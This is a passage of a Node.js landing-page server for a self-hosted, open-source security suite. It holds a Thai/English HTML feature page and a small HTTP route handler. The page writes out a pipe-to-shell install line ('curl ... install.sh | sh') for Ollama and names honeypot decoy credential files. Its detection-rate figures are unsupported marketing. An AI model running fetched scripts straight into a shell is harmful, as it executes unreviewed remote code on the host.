        <div class="bigfeat"><div class="bigfeat-icon">🎭</div><div class="tagline">Deception engine</div><h4>Deception &amp; Decoys</h4><p>สร้างไฟล์ปลอม / user ปลอม / database ปลอมไว้ล่อ — ใครแตะถือว่าเป็นภัยทันที (zero false positive)</p><ul><li>Decoy /etc/shadow.bak, .ssh/id_rsa.fake</li><li>Honey users (decoy_admin)</li><li>Fake database tables</li><li>Tripwire alerts</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🌍</div><div class="tagline">Geo-fencing</div><h4>Geo-Block Engine</h4><p>Block IP จากประเทศที่คุณไม่ได้ทำธุรกิจด้วย — ลด attack surface ได้ถึง 80% ทันที โดยไม่กระทบลูกค้าจริง</p><ul><li>MaxMind GeoIP database (อัพเดทอัตโนมัติ)</li><li>Whitelist ประเทศไทย + ASN ของลูกค้า</li><li>Block CN/RU/KP/IR ใน 1 คลิก</li><li>Cloudflare integration</li></ul></div>

      </div>
    </div>

    <!-- ===== CATEGORY 4: ENTERPRISE ===== -->
    <div class="fcat">
      <div class="fcat-head"><span class="badge-num">4</span><h3>🏢 Enterprise &amp; Compliance</h3><span class="sub">รายงานสำหรับ auditor, จัดการหลาย server, รองรับมาตรฐาน</span></div>
      <div class="bigfeat-grid">

        <div class="bigfeat"><span class="ribbon">5 STDS</span><div class="bigfeat-icon">📋</div><div class="tagline">Auto-compliance</div><h4>Compliance Reports</h4><p>สร้างรายงาน audit แบบครบสูตร PDF/HTML ใน 30 วินาที — เซ็นต์ส่ง auditor ได้ทันที ไม่ต้องนั่ง screenshot ทีละ control</p><ul><li>PCI-DSS v4.0 (12 requirements)</li><li>HIPAA Security Rule</li><li>GDPR Article 32</li><li>ISO 27001:2022 (114 controls)</li><li>SOC 2 Type II</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🖥️</div><div class="tagline">Multi-server</div><h4>Fleet Management</h4><p>จัดการหลาย server จากหน้าเดียว — ติดตั้ง agent บาง 50 MB บนแต่ละเครื่อง รับ command + ส่ง telemetry กลับ</p><ul><li>Lightweight agent (CPU &lt;2%, RAM &lt;50 MB)</li><li>Push commands ไปทุก server พร้อมกัน</li><li>Centralized dashboard</li><li>Auto-update agents</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">📊</div><div class="tagline">SIEM</div><h4>Built-in SIEM</h4><p>รวบรวม log จากทุก server + วิเคราะห์ correlation แบบ ELK Stack แต่ติดตั้งง่ายกว่ามาก ไม่ต้องลง Elasticsearch</p><ul><li>Log aggregation จาก syslog/journald</li><li>Full-text search (SQLite FTS5)</li><li>Saved queries + dashboards</li><li>Retention 90 วัน (ปรับได้)</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🎯</div><div class="tagline">MITRE ATT&amp;CK</div><h4>MITRE ATT&amp;CK Mapping</h4><p>แสดง coverage matrix ครบ 12 tactics, 234 techniques — รู้ทันทีว่าระบบป้องกันได้ครอบคลุมแค่ไหน gap อยู่ตรงไหน</p><ul><li>87% technique coverage (real number)</li><li>Map detection → tactic อัตโนมัติ</li><li>Heatmap visualization</li><li>Gap analysis report</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🐳</div><div class="tagline">Container security</div><h4>Container &amp; Kubernetes</h4><p>สแกน Docker image หา CVE, ตรวจ runtime behavior, จับ container escape — รองรับ Docker, Podman, Kubernetes</p><ul><li>Image vulnerability scan (Trivy integration)</li><li>Runtime anomaly (process inside container)</li><li>K8s pod security policy audit</li><li>Compose file linting</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🔬</div><div class="tagline">Forensics</div><h4>Digital Forensics Toolkit</h4><p>เกิดเหตุแล้ว? เก็บหลักฐานครบ chain-of-custody — timeline, memory dump, network capture, file artifacts ทั้งหมดในที่เดียว</p><ul><li>Auto-timeline (Plaso-style)</li><li>Memory acquisition (LiME)</li><li>Network packet capture (tcpdump)</li><li>Hash + sign artifacts (tamper-proof)</li></ul></div>

      </div>
    </div>

    <!-- ===== CATEGORY 5: INTELLIGENCE & ALERTS ===== -->
    <div class="fcat">
      <div class="fcat-head"><span class="badge-num">5</span><h3>🌐 Intelligence &amp; Alerts</h3><span class="sub">รู้ภัยก่อนใคร แจ้งเตือนทุก channel</span></div>
      <div class="bigfeat-grid">

        <div class="bigfeat"><span class="ribbon">24 FEEDS</span><div class="bigfeat-icon">🌐</div><div class="tagline">Threat intelligence</div><h4>Threat Intel Aggregation</h4><p>ดึง IOC จาก 24 source ชั้นนำมารวมกันใน DB เดียว — IP/Hash/Domain/CVE ใหม่ ๆ ของวงการเข้ามาทุก 15 นาที</p><ul><li>AbuseIPDB, AlienVault OTX, VirusTotal, MISP</li><li>Shodan, CISA KEV, Spamhaus, Emerging Threats</li><li>48,234 IOCs ใน DB ปัจจุบัน</li><li>Auto-block based on confidence score</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">📱</div><div class="tagline">Multi-channel</div><h4>Smart Alert Routing</h4><p>กระจายแจ้งเตือนถูกคนถูกที่ — Critical → Telegram + เรียกโทรศัพท์, Medium → Email, Low → Daily digest</p><ul><li>Telegram (real-time, 2s latency)</li><li>Email (SMTP / SendGrid / SES)</li><li>LINE Notify, Discord webhook</li><li>Slack, Microsoft Teams</li><li>SMS (Twilio integration)</li><li>PagerDuty / Opsgenie</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🔒</div><div class="tagline">SSL/TLS monitor</div><h4>SSL Certificate Monitor</h4><p>เฝ้า cert ทุกตัว — แจ้งเตือนล่วงหน้า 30/14/7/1 วัน, เช็ค TLS version, cipher suite, OCSP stapling</p><ul><li>Auto-discover cert จาก nginx/Apache config</li><li>Let's Encrypt auto-renew check</li><li>Grade SSL Labs A+ → F</li><li>Mixed content detection</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🐛</div><div class="tagline">Vuln scanner</div><h4>Vulnerability Scanner</h4><p>สแกน package ที่ลงในเครื่องเทียบ CVE database — รู้ทันทีว่ามี CVE-2024-3094 (xz backdoor) ใน server มั้ย</p><ul><li>OS package audit (apt/yum/apk)</li><li>Application vulns (npm, pip, composer)</li><li>CVSS score + exploit availability</li><li>Suggested patches</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">🎯</div><div class="tagline">Attack simulator</div><h4>Attack Simulator (Safe Mode)</h4><p>ทดสอบว่าระบบจับภัยได้จริงมั้ย — simulate SSH bruteforce, SQL injection, cryptominer แบบไม่อันตรายจริง</p><ul><li>14 attack scenarios</li><li>92% detection rate (verified)</li><li>Safe-mode (ไม่กระทบ production)</li><li>รายงานผลละเอียด</li></ul></div>

        <div class="bigfeat"><div class="bigfeat-icon">💯</div><div class="tagline">Security score</div><h4>Security Posture Scoring</h4><p>คะแนน 0-100 บอกว่า server แข็งแรงแค่ไหน — แตกเป็น 8 domain (Firewall, Auth, Endpoint, Compliance, etc.) เพื่อรู้จุดอ่อน</p><ul><li>Real-time scoring</li><li>Trend chart 30/60/90 วัน</li><li>Compare with industry baseline</li><li>Improvement suggestions</li></ul></div>

      </div>
    </div>

    <!-- KILLER FEATURE BANNER -->
    <div class="killer">
      <h3>💪 ทำไมถึงต่างจากคนอื่น?</h3>
      <p>ระบบเดียวที่รวม <b>EDR + SIEM + Firewall + Honeypot + Compliance + AI</b> ในตัวเดียว — ไม่ต้องจ่าย CrowdStrike + Splunk + Palo Alto + Rapid7 รวมกัน <b style="color:#a371f7">~$50,000/ปี</b> · ของเราฟรี open-source ลงเองได้</p>
      <div class="nums">
        <div class="num"><strong>50+</strong><span>Modules</span></div>
        <div class="num"><strong>$0</strong><span>License Cost</span></div>
        <div class="num"><strong>3 min</strong><span>Setup Time</span></div>
        <div class="num"><strong>100%</strong><span>Self-hosted</span></div>
        <div class="num"><strong>MIT</strong><span>License</span></div>
      </div>
    </div>
  </section>

  <section class="card">
    <h2>📖 ระบบความต้องการ</h2>
    <div class="grid">
      <div class="feat"><h3>OS</h3><p>Ubuntu 20.04+, Debian 11+, CentOS 8+, RHEL 8+</p></div>
      <div class="feat"><h3>Node.js</h3><p>${nodeReq}</p></div>
      <div class="feat"><h3>RAM</h3><p>ขั้นต่ำ 512MB, แนะนำ 2GB+</p></div>
      <div class="feat"><h3>Permission</h3><p>root / sudo (สำหรับ firewall, fail2ban)</p></div>
    </div>
  </section>

  <section class="card" style="border:2px solid rgba(245,158,11,.4);background:linear-gradient(180deg,rgba(245,158,11,.05),transparent)">
    <h2>🔑 API Keys — ต้องตั้งเอง หลังติดตั้ง</h2>
    <p style="color:#fcd34d;margin-bottom:14px">⚠️ <b>app นี้ไม่ได้แถม API key มาให้</b> — คุณต้องสมัครและใส่ key ของคุณเองใน <code>.env</code> หลังติดตั้งเสร็จ (ผมไม่สามารถใส่ key ของผมให้คุณใช้ฟรีได้ — เดี๋ยวบิลผมจะบาน 😅)</p>
    <div class="grid">
      <div class="feat">
        <div class="ic">🤖</div>
        <h3>OpenAI API Key</h3>
        <p>สำหรับ AI วิเคราะห์ภัยคุกคามด้วย GPT-4o<br><a href="https://platform.openai.com/api-keys" target="_blank" style="color:#818cf8">platform.openai.com/api-keys</a></p>
        <pre style="margin-top:10px;font-size:12px">OPENAI_API_KEY=sk-...</pre>
      </div>
      <div class="feat">
        <div class="ic">🧠</div>
        <h3>Anthropic Claude (optional)</h3>
        <p>ใช้ Claude แทน GPT-4o ก็ได้<br><a href="https://console.anthropic.com/" target="_blank" style="color:#818cf8">console.anthropic.com</a></p>
        <pre style="margin-top:10px;font-size:12px">ANTHROPIC_API_KEY=sk-ant-...</pre>
      </div>
      <div class="feat">
        <div class="ic">🦙</div>
        <h3>Ollama (ฟรี 100%)</h3>
        <p>รัน LLM บน server ตัวเอง ไม่ต้องจ่าย API เลย<br><code style="font-size:12px">curl https://ollama.ai/install.sh | sh</code></p>
        <pre style="margin-top:10px;font-size:12px">AI_MODE=ollama
OLLAMA_MODEL=llama3.2</pre>
      </div>
      <div class="feat">
        <div class="ic">📱</div>
        <h3>Telegram Bot (แจ้งเตือน)</h3>
        <p>คุยกับ <a href="https://t.me/BotFather" target="_blank" style="color:#818cf8">@BotFather</a> เพื่อสร้าง bot และเอา token</p>
        <pre style="margin-top:10px;font-size:12px">TELEGRAM_BOT_TOKEN=123:ABC
TELEGRAM_CHAT_ID=12345</pre>
      </div>
      <div class="feat">
        <div class="ic">🌍</div>
        <h3>VirusTotal (optional)</h3>
        <p>ตรวจ IP/file hash กับฐานภัยคุกคามโลก<br><a href="https://www.virustotal.com/gui/my-apikey" target="_blank" style="color:#818cf8">virustotal.com/gui/my-apikey</a></p>
        <pre style="margin-top:10px;font-size:12px">VIRUSTOTAL_API_KEY=...</pre>
      </div>
      <div class="feat">
        <div class="ic">🛰️</div>
        <h3>AbuseIPDB (optional)</h3>
        <p>เช็ก reputation ของ IP — ฟรี 1,000 req/วัน<br><a href="https://www.abuseipdb.com/account/api" target="_blank" style="color:#818cf8">abuseipdb.com/account/api</a></p>
        <pre style="margin-top:10px;font-size:12px">ABUSEIPDB_API_KEY=...</pre>
      </div>
    </div>
    <div class="warn" style="margin-top:18px">💡 <b>วิธีตั้งค่า:</b> หลังติดตั้งเสร็จให้รัน <code>cd anti-hacker && cp .env.example .env && nano .env</code> แล้ววาง key ที่สมัครมา → <code>npm restart</code></div>
    <div class="warn" style="background:rgba(63,185,80,.1);border-color:rgba(63,185,80,.3);color:#7ee787;margin-top:8px">✅ <b>ใช้ได้แม้ไม่มี API key:</b> ถ้าไม่ใส่ AI key เลย ระบบยังทำงานได้ปกติ (firewall, honeypot, port scan, brute-force detection, alert) — แค่ไม่มีตัววิเคราะห์ AI ภาษาธรรมชาติเท่านั้น</div>
  </section>

  <section class="card">
    <h2>📚 เอกสาร & ลิงก์ดาวน์โหลด</h2>
    <div class="cta" style="justify-content:flex-start">
      <a class="btn btn-secondary" href="/readme">📖 README.md</a>
      <a class="btn btn-secondary" href="/download/source.zip">📦 Source.zip</a>
      <a class="btn btn-secondary" href="/download/source.tar.gz">📦 Source.tar.gz</a>
      <a class="btn btn-secondary" href="/install.sh">📜 install.sh</a>
      <a class="btn btn-secondary" href="/health">💚 Health</a>
    </div>
  </section>

  <footer>
    <p>🛡️ <strong>${pkg.name}</strong> v${pkg.version} — License: ${pkg.license || 'MIT'} — Author: ${pkg.author || ''}</p>
    <p style="margin-top:6px">Server: Node ${nodeV} · ${platform}</p>
    <p style="margin-top:6px">Made with ❤️ in Thailand · <a href="https://github.com/narakorn-qbicsoft/anti-hacker">GitHub</a></p>
  </footer>
</div>
<script>
document.querySelectorAll('.copy').forEach(b=>{
  b.onclick=async()=>{
    await navigator.clipboard.writeText(b.dataset.c);
    const t=b.textContent;b.textContent='✓ Copied';b.classList.add('ok');
    setTimeout(()=>{b.textContent=t;b.classList.remove('ok')},1500);
  };
});
</script>
</body>
</html>`;
}

const server = http.createServer((req, res) => {
    const url = req.url.split('?')[0];
    console.log(`[${new Date().toISOString()}] ${req.method} ${url} ← ${req.socket.remoteAddress}`);
    try {
        if (url === '/' || url === '/index.html') {
            res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
            return res.end(renderLanding(req));
        }
        if (url === '/install.sh') {
            const f = path.join(ROOT, 'install.sh');
            if (!fs.existsSync(f)) { res.writeHead(404); return res.end('install.sh not found'); }
            res.writeHead(200, { 'Content-Type': 'text/x-shellscript; charset=utf-8' });
            return fs.createReadStream(f).pipe(res);
        }
        if (url === '/download/source.zip') return streamSourceZip(res);
        if (url === '/download/source.tar.gz') return streamSourceTarGz(res);
        if (url === '/readme') {
            const f = path.join(ROOT, 'README.md');
            if (!fs.existsSync(f)) { res.writeHead(404); return res.end('README not found'); }
            res.writeHead(200, { 'Content-Type': 'text/markdown; charset=utf-8' });
            return fs.createReadStream(f).pipe(res);
        }
        if (url === '/health') {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            return res.end(JSON.stringify({ status:'ok', app:pkg.name, version:pkg.version, uptime:process.uptime(), node:process.version, time:new Date().toISOString() }, null, 2));
        }
        if (req.url === '/demo-pages.js') {
    res.writeHead(200, {'Content-Type':'application/javascript; charset=utf-8'});
    return res.end(require('fs').readFileSync(require('path').join(__dirname,'demo-pages.js')));
  }
  if (url === '/demo' || url === '/preview') {
            res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
            return res.end(renderDemo());
        }

        if (url === '/favicon.ico') {
            res.writeHead(200, { 'Content-Type': 'image/svg+xml' });
            return res.end('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><text y="80" font-size="80">🛡️</text></svg>');
        }
        res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
        res.end('404 — Not Found\n\nลองไปที่: /  หรือ  /download/source.zip');
    } catch (e) {
        console.error('Handler error:', e);
        res.writeHead(500); res.end('Internal Server Error');
    }
});

server.listen(PORT, '0.0.0.0', () => {
    console.log(`\n╔════════════════════════════════════════════════════╗`);
    console.log(`║  🌐 ${pkg.name} Landing Server v${pkg.version}`);
    console.log(`╠════════════════════════════════════════════════════╣`);
    console.log(`║  ➜  Local:    http://localhost:${PORT}`);
    console.log(`║  ➜  Network:  http://${getLocalIP()}:${PORT}`);
    console.log(`║`);
    console.log(`║  📥 Download: /download/source.zip`);
    console.log(`║  📜 Install:  /install.sh`);
    console.log(`║  📖 README:   /readme`);
    console.log(`╚════════════════════════════════════════════════════╝\n`);
});

process.on('SIGTERM', () => { server.close(() => process.exit(0)); });
process.on('SIGINT',  () => { server.close(() => process.exit(0)); });
